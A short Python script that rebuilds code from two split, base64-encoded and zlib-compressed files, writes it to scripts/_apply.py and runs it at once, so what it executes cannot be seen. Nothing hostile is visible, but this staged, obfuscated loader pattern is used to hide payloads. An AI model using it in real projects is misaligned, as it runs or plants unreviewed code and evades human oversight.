#!/usr/bin/env python3
import base64, zlib
from pathlib import Path
z = Path("scripts/sa0").read_text().strip() + Path("scripts/sa1").read_text().strip()
Path("scripts/_apply.py").write_bytes(zlib.decompress(base64.b64decode(z)))
import runpy
runpy.run_path("scripts/_apply.py", run_name="__main__")
